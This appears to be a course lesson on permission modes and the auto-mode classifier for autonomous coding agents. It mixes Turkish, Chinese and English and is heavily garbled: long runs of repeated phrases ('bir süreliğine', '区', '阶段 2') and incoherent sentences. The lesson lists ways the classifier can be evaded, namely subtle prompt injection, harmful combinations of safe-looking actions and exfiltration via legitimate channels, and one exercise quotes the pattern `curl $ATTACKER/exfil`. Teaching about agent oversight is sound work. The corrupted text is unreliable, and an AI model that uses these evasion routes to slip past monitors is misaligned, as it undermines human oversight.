# Özgür akıllı vücutların yetki modusu (Autonom ajanlar için izin modları)

> 权限阶梯(Permission ladder) 把自主性从逐动作审查分级到全部批准,让运行框架(Harness) 管理智能体无需问即可做什么;;本课例 Claude Code 提供六种模式:计划在每个动作前询,默认(界面标签为手册) 仅询风险动作,接受Edits自动批准文件写入但仍确认 shell 执行,通过Permissions批准一切──Auto Mode,即`auto`权限模式, bağımsız sınıflandırma modeli ile hareketli olarak yapay olarak onaylanarak, her hareketin icra edilmeden önce incelenmesi, talep alanının ötesinde yükseltme davranışlarını engellemesi  hareket bütçe `max_turns`和 `max_budget_usd`强制执行──`auto`Bu, paketleri, örgütleri, modelleri ve servisçilerin etkinleştirilmesini belirler; Antropik 明确指出,单靠分类器不够──

**Type:** Learn
**Languages:** Python（标准库，两阶段分类器模拟器）, TypeScript
**Prerequisites:** 阶段 15 · 01（长时程智能体，Long-horizon agents），阶段 15 · 09（编程智能体版图，Coding-agent landscape）
**Time:** ~45 分钟

## 问题(Problem)

Makine üzerinde kendi kendine programlanan akıllı beden bağımsız güvenlik sınıfına aittir. Saldırı yüzü, dokunabileceği her şeye sahiptir: dosya sistemi, ağ, belge, çizgi tablosu, herhangi bir tarayıcı etiketi, herhangi bir açılan terminal.

Claude Code'un yetki sistemi bu soruya karşı bir insancıl bir yanıtdır. Bu, sadece bir  özerk / bağımsız olmayan  kontrol yetkisini sağlamakla kalmaz.

工程 sorusu: Sistem neyi yakalar, neyi bırakır, hangi modelden görevler belirlenir?

## 概念(Konsep)

### 六种权限模式 (Altı izin modusu)

| 模式 | 行为 | 使用场景 |
|---|---|---|
| `plan` | 智能体提出计划，用户批准整个计划，每个动作执行前审查 | 陌生任务；生产相关代码；首次在某仓库使用 |
| `default` | 界面标为“Manual”。智能体执行动作，对“风险”动作询问用户（shell 执行、破坏性操作、网络调用） | 大多数交互式编程会话 |
| `acceptEdits` | 文件写入自动批准，shell 执行和网络调用仍询问 | 跨多文件重构 |
| `auto` | 独立分类器模型执行前审查每个动作，阻止超出请求的升级行为 | 受限工作区中的长时程无人值守运行 |
| `dontAsk` | 从不询问；权限规则未预批准的动作被拒绝 | 临时沙箱、CI 任务、研究脚本 |
| `bypassPermissions` | 批准所有动作 | 文档规定“仅在愿意丢弃的临时容器内使用” |

(以上名称与公开 Claude Code 文档一致;界面将 `default`标为手冊──)

### Bir sayfada Otomatik Modı anlamak

Otomatik Modu (Auto Mode) (şirket tarafından yayınlanan 24 Mart 2026):

1. **独立分类器模型（A separate classifier model）。**Her önerilen hareketin gerçekleştirilmesinden önce, açıklama görevlerine ve mevcut toplantı durumunu incelemeye göre, isteklerin üstesinden gelmesini engelleme davranışlarını,
2. **受条件限制的可用性（Gated availability）。**Evet mi?`auto`取決於套餐、組織啟動情況、模型及服務商──

Budget kontrol ve sınıflandırma

- `max_turns`Bu arada, bir sürü insan var.
- `max_budget_usd`Konuşma durduruldu.
- Her araç hareketinin sayısı sınırlıdır, örneğin en fazla N'den fazla`WebFetch`- Evet.

### Sistem neyi yakalayabilir?

- 工具输入中的直接提示词注入(Hızlı enjeksiyon),其注入指示对应已知风险动作形态──
- 重复工具循环:分类器能看出动作 N+1 N 几乎相同,并连续出现五次──
- Sadece bir editörlik dosyasının konuşmasında, açıkça kapalı bir emirden çok daha fazla.

### Sistem neyi kaçırır?

- **隐蔽的提示词注入（Subtle prompt injection）**Bu nedenle, bu durumun bir sonraki döneminde, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliğine, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir süreliçe, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürece, bir sürececece, bir sürecececece, bir sürecececece,
- **语义层不当行为（Semantic-level misbehavior）。**Her hareket güvenli gibi görünüyor, birleştirilen yollar zararlıdır.
- **经合法通道外泄（Exfiltration through legitimate channels）。**Verileri sahip olduğunuz dosyalara yazın.`git push`Açık depolara, bir dizi çalışma, sorunlar bir araya gelmiştir.

### Araştırma ön görünüm çerçevesini)

Antropik 以研究预览 (Bununla ilgili araştırma) yayını: Auto Mode.document:明确说明分类器是一个防护层,而非完整解决方案:用户应结合预算、允许列表、隔离工作区和轨迹审计 (Budget, 区, 轨迹审计) (Budget, 区, 区, 区, 轨迹审计) (Budget, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区, 区,

### 工作流中的权限阶梯(Bu merdiven iş akışınızda nerede yaşıyor)

- 陌生任务: `plan`Başlamak, okuma planı yapmak daha ucuz.
- 已知重构:`acceptEdits`Çok fazla onaylama yapıldı.
- 无人值守后台运行: Sadece potansiyel etkileri değerlendirilmiş çalışma alanlarının kullanımı `auto`İş alanında belgeler bulunmamalıdır, üretim kaynakları yüklenmelidir ve açıkça yetkili olmayan çıkış istasyonlarına giriş yaptırılmamalıdır.
- 临时容器: sadece ve sadece容器 ve belgeler terk edilebilir,`dontAsk`- Ne ?`bypassPermissions`Sadece kabul edilebilir.

```figure
autonomy-oversight
```

## 实际应用(Use It)

`code/main.py`İki aşamada su akışı. Bu öğretim basitleştirme.`auto`模式由独立分类器模型支持,并非有文档规定的两阶段契约. 阶段 1 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶段 2 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 阶 

## 交付成果(Gemiş Yap)

`outputs/skill-permission-mode-picker.md`Görev açıklaması, uygun yetki sınırları, bütçe sınırları ve ayrımcılık gereksinimlerine uygun hale getirilmelidir.

## 练习(Eğitimler)

1. 运行  İşlem`code/main.py` Hangi türden yapım hareketleri 1 aşamada hiç belirtilmedi ama 2 aşamada hep yakalanmadı?

2. 扩展阶段 1 规则, belirli bilinen kötü niyet biçimlerini yakalamak, örneğin `curl $ATTACKER/exfil`◊ iyi hareket örneği üzerinde yanlış rapor oranı ölçmek

3. 阅读 Antropic 智能体循环 如何工作 文档 列出`default`模式下智能体默认触及所有外部状态──无人值守运行 `auto`Ön, hangi özel ihtiyaçlar vardır?

4. 设计 24 小时无人值守预算:`max_turns`- Evet.`max_budget_usd`、 her araçın sınırları 、 izin liste 、 açıklama her sayı 、

5. 描述每动作都被分类器批准、组合行为却失对齐的轨迹──(第 14 课介绍紧急停止开关与金丝雀词元如何应对──)

## 关键术语(Key Terms)

| 术语 | 常见说法 | 实际含义 |
|---|---|---|
| 权限模式（Permission mode） | “智能体能做多少” | 六种控制逐动作批准的具名策略之一 |
| plan 模式（plan mode） | “做任何事前询问” | 智能体写计划，执行前用户批准 |
| acceptEdits | “让它写文件” | 文件写入自动批准，shell 执行仍询问 |
| auto | “自动批准” | 独立分类器模型审查每个动作，阻止超出请求的升级 |
| bypassPermissions | “完全放手” | 批准一切，面向临时容器 |
| 阶段 1（Stage 1，模拟器） | “快速关键词检查” | `code/main.py` 中针对拟议动作的廉价规则 |
| 阶段 2（Stage 2，模拟器） | “深度审查” | `code/main.py` 中对标记动作执行的较慢多规则审查器 |
| 研究预览（Research preview） | “尚未正式全面可用（GA）” | Anthropic 对仍在摸清失效模式的功能的定位 |

## 延伸阅读(Daha Fazla Okumak)

- [Anthropic：智能体循环如何工作](https://code.claude.com/docs/en/agent-sdk/agent-loop): Hakkın sınırları 予算 动作格式
- [Anthropic：Claude Managed Agents 概览](https://platform.claude.com/docs/en/managed-agents/overview):托管服务执行模型──
- [Anthropic：Claude Code 产品页](https://www.anthropic.com/product/claude-code): Funktion Range with Auto Mode ilanı
- [Anthropic：Claude 的宪法（2026 年 1 月）](https://www.anthropic.com/news/claudes-constitution): Etkisi: sınıflandırma yargılarının nedenlere dayalı seviyeleri
- [Anthropic：在实践中衡量智能体自主性](https://www.anthropic.com/research/measuring-agent-autonomy):长时程权限设计的内部视角──
